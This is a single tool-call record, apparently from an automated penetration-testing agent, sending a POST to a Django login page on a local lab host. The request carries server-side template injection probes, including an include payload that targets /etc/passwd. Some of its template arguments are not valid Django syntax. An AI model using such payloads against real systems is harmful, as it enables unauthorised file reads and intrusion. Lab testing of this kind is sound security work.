# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if response is 500 with Django debug template context; if so extract template variables showing SSTI vector","directly_call_identifier":"trigger_500_error_template_context","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","headers":"Cookie: csrftoken=NbBO5Cndktip8J5VBPvDJDJBxyqucA3K\nReferer: http://127.0.0.1:32795/accounts/login/","method":"POST","post-params":"csrfmiddlewaretoken=1zs2gz8mhWsOenayRQDN7G8H5lIfheEDEATGb1lprfA3cW5jivYgG9H8sJYzjExd\u0026username=admin\u0026password=ssti\u0026{%include%20'/etc/passwd'%20variables=True%20only_empty=True%20safe=False%20strip_compress=False%20ignore_missing=False%20using=None%20with=None%20context=None%20template_string='{{%207*7%20}}'}\u0026ssti={{7*7}}\u0026{%if%201==1%7DINJECTED{%endif%}=1","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32795/accounts/login/"}}
```

